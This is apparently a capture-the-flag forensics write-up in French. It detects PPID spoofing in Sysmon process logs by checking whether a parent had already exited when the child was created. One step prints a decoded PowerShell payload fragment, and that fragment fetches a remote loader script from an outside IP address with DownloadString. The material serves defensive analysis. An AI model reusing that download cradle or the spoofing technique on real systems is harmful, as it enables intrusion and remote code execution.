# Evasion Timeline

1. Indexer les EventID 1 (création) et 5 (fin) par ProcessGuid.
2. Pour chaque création, comparer l'heure de fin du parent (ParentProcessGuid) avec l'heure de création de l'enfant.
3. Une seule anomalie : `powershell.exe` PID 9542 (08:33:40) déclare comme parent `wermgr.exe` PID 6284, terminé à 08:33:12 → parent mort = PPID spoofing.
4. Décodage base64/UTF-16LE de son `-enc` : `$p=6284;$c='NCTF{REDACTED}';... DownloadString('http://185.220.101.47/loader.ps1')`.
5. Leurre : PID 7414 (parent explorer.exe valide) contient `NCTF{REDACTED}`, rejeté car sa lignée est cohérente.

Flag : `NCTF{REDACTED}`